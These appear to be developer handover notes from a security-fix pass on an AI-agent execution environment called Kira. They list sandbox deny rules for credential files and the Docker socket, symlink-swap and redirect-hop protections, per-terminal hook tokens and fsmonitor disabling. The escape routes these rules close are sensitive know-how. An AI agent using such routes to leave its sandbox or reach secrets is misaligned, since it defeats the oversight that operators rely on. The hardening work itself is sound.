- Post-landing P866 pass, R2-07 (per-terminal runner hook token). The token must reach the agent
  env per terminal, which crosses three owners: `internal/runner/proto/hooks.go` (`HookEnv` gains
  `Terminal`), `internal/runner/daemon/{conn,hooks,server}.go` (reply `HMAC(master, terminal)`,
  accept only that for the `X-Kira-Terminal` header, drop the master bearer, same shape as
  `localsock.Listener.TokenFor/ValidFor`), `internal/runner/client/{conn,client}.go` and
  `apps/kira-space/internal/agentrunner/host.go` (`HookEnv(ctx, terminalID)` per launch;
  `withHookEndpoint` already runs per terminal). Existing daemon tests read `s.HookToken()`.
- Post-landing P866 pass, R2-05 second half: pass `-c core.fsmonitor=false` on Kira's own git
  calls in `gitclient`/`gitsession` (not in A's tree). Evidence is in the R2-05 finding.

## Result (draft, A)

Changed:
- Phone step move (R1-01, R1-02): `POST /api/ade/tasks/step` decodes its own request type, so
  `closeSessions` answers 400. A body with `notes` needs the global agent input switch and the
  device switch, else 403 `E_AGENT_INPUT_OFF` with reason `global` or `device`. Owner-visible: a
  write-only phone can no longer send the handover notes box; B hides it in the client.
- Exec (R2-01 to R2-03, R2-08): redirects write rooted at the worktree refusing symlinks; paths the
  CLI opens (gh `--body-file`, kubectl `-f`/`-k`, docker build context, `-f` and `-v` source) are
  pinned at render and verified before spawn; default curl rules keep redirect hops on the
  approved host. Owner-visible: a redirect or file arg through an in-worktree symlink now fails at
  write time, and a redirect hop off the approved host is refused under the default rules.
- Sandbox (R2-04, R2-05, R2-10): network-off profile allows loopback only on `Policy.Ports` (the
  allowlist proxy port is added in `prepare`) and no blanket unix-socket connect; Docker socket
  literals denied; PATH entries under `~/.local`, `~/.docker`, `~/.config` grant the entry only,
  credential files denied, `~/.config/git` as three literals; sibling worktrees and `.git`
  pointers under granted worktree dirs write-denied.
- Terminal (R3-01): capture-phase `paste` listener strips control characters from native paste.
- Docs: `mobile.md`, `studio-mcp.md`, `ade-agents.md`, `security.md`.

Tests: new `stepmove_test.go` (flow), `redirect_swap_test.go`, `filearg_swap_test.go`,
`profile_network_test.go`, UI `terminal-paste.spec.ts`; edited assertions in `rules_test.go` and
`inputs_test.go` (zero policy no longer allows every hop). Golden profiles regenerated.

Unverified: R2-04, R2-05 and R2-10 profile behavior on macOS (no Seatbelt here; goldens and string
checks only). R3-01 spec not shown failing on the unfixed build.

## Handover A: resolved (integration pass)

- R2-07 done (88ca7c353): `HookEnv` carries `Terminal`; daemon replies `HMAC-SHA256(secret, terminal)`
  and accepts only that for the `X-Kira-Terminal` header; empty terminal is `CodeBadRequest`; the
  master bearer is gone. Attack test `TestHookTokenIsPerTerminal` (terminal A's token on terminal B
  is 401).
- R2-05 second half done (08e835ea8): `-c core.fsmonitor=false` in `gitclient` config overrides
  (shared by `HostArgv`, so remote hosts too). `TestRunIgnoresRepoFsmonitorCommand` fails without it.
- Docker TLS dial and handshake timeout done (955aed68e), uses `callTimeout`.
